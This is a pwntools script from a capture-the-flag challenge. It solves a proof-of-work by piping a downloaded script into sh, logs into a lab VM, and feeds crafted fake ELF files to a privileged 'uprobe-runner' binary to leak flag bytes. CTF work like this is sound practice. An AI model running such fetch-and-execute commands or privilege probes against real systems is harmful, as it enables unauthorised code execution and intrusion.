#!/usr/bin/env python3
from pwn import *
import subprocess
import re

context.log_level = 'info'

r = remote('136.107.76.27', 5000)

# Receive POW challenge
data = r.recvuntil(b'solution:')
log.info(f"Received POW prompt")

# Extract the challenge - the full challenge string
match = re.search(rb'sh -s (s\.[^\s]+)', data)
if match:
    challenge = match.group(1).decode()
    log.info(f"Challenge: {challenge}")

    # Solve POW
    result = subprocess.run(
        f'curl -sSfL https://pwn.red/pow | sh -s {challenge}',
        shell=True, capture_output=True, text=True, timeout=120
    )
    solution = result.stdout.strip()
    log.info(f"Solution length: {len(solution)}")

    if not solution or not solution.startswith('s.'):
        log.error(f"POW failed: {result.stderr}")
        exit(1)

    r.sendline(solution.encode())

    # Wait for QEMU to boot and login prompt
    log.info("Waiting for login prompt...")
    r.recvuntil(b'buildroot login:', timeout=60)

    log.info("Sending ctf username...")
    r.sendline(b'ctf')

    # Wait for shell prompt - be more careful here
    sleep(1)
    r.recvuntil(b'$ ', timeout=10)
    log.info("Got shell!")

    # First check what decoded flag bytes we have
    print("\n=== Flag bytes decoded ===")
    print(f"117 = {chr(117)}")
    print(f"111 = {chr(111)}")
    print(f"102 = {chr(102)}")
    print(f"116 = {chr(116)}")
    print(f"First 4 bytes: uoft")
    print("===========================\n")

    # Try creating fake ELF with valid magic to see if more data gets leaked
    commands = [
        # Create a minimal ELF-like file that passes magic check
        'printf "\\x7fELF\\x02\\x01\\x01\\x00" > /tmp/fake',
        'uprobe-runner /tmp/fake 1 2>&1',
        # Try with different ELF class values to trigger different errors
        'printf "\\x7fELF\\x01\\x01\\x01\\x00" > /tmp/fake32',  # 32-bit
        'uprobe-runner /tmp/fake32 1 2>&1',
        # Create fake with valid header but invalid program headers
        'printf "\\x7fELF\\x02\\x01\\x01\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x02\\x00\\x3e\\x00\\x01\\x00\\x00\\x00" > /tmp/fake64',
        'uprobe-runner /tmp/fake64 1 2>&1',
        # Verify busybox isn't keeping root
        'id',
        # Try using busybox applets that might retain setuid
        '/bin/busybox --list | head -20',
    ]

    for cmd in commands:
        log.info(f"Sending: {cmd}")
        r.sendline(cmd.encode())
        sleep(0.5)
        try:
            output = r.recvuntil(b'$ ', timeout=5)
            print(output.decode())
        except:
            print(r.recv(timeout=2).decode())

    r.interactive()
else:
    log.error("Could not find challenge")
    print(data)
    r.interactive()
